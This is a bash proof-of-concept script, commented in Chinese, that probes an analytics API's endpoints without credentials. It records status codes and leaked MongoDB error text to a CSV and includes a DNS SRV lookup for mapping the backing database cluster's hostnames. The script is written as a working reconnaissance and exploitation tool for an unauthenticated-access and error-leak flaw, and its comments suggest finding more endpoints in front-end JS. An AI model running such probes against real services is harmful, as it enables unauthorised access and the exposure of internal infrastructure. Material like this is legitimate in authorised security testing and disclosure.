#!/usr/bin/env bash
# 统计 API 零鉴权 + MongoDB 驱动异常透传 复现脚本
# 用法: HOST=analyticsapi.example.com bash analytics_unauth_mongo_error_leak.sh
# 前置: 零 Cookie / 零 Authorization；本机有全局代理/TUN 时依赖 --noproxy '*'
set -u
HOST="${HOST:?set HOST=<analytics host>}"
ORG="${ORG:-1:default-org}"
Q="orgId=${ORG}&timeResolution=month&from=2020-01-01&to=2026-12-31"
OUT="${OUT:-matrix_analytics.csv}"
: > "$OUT"; echo "endpoint,status,bytes,error_snippet" >> "$OUT"

# 已知命中过的端点（材料仅确认这些名字，其余端点自行从前端 JS / 路由字典补）
EPS="getAttendances getAttendanceTotal getAttendancesPerUser getMinutesWatchedPerUser getAttendanceDuration getPageViews"

for ep in $EPS; do
  body=$(mktemp)
  code=$(curl -sk --noproxy '*' --max-time 20 -o "$body" -w '%{http_code}' \
        -A 'Mozilla/5.0' -H 'Accept: application/json' \
        "https://${HOST}/analytics/${ep}?${Q}")
  size=$(wc -c < "$body" | tr -d ' ')
  snip=$(tr -d '\n\r' < "$body" | cut -c1-200 | sed 's/,/;/g')
  echo "${ep},${code},${size},\"${snip}\"" >> "$OUT"
  echo "[$code ${size}B] ${ep}  ${snip}"
  rm -f "$body"
  sleep 1
done

echo "--- matrix -> $OUT"
echo "判据: 500 + error 含 'ENOTFOUND *.mongodb.net' 或 'MongoServerSelectionError' => 未鉴权到达数据层且异常未脱敏"
echo "反向核验: curl -s --noproxy '*' 'https://cloudflare-dns.com/dns-query?name=_mongodb._tcp.<projectid>.mongodb.net&type=SRV' -H 'accept: application/dns-json'"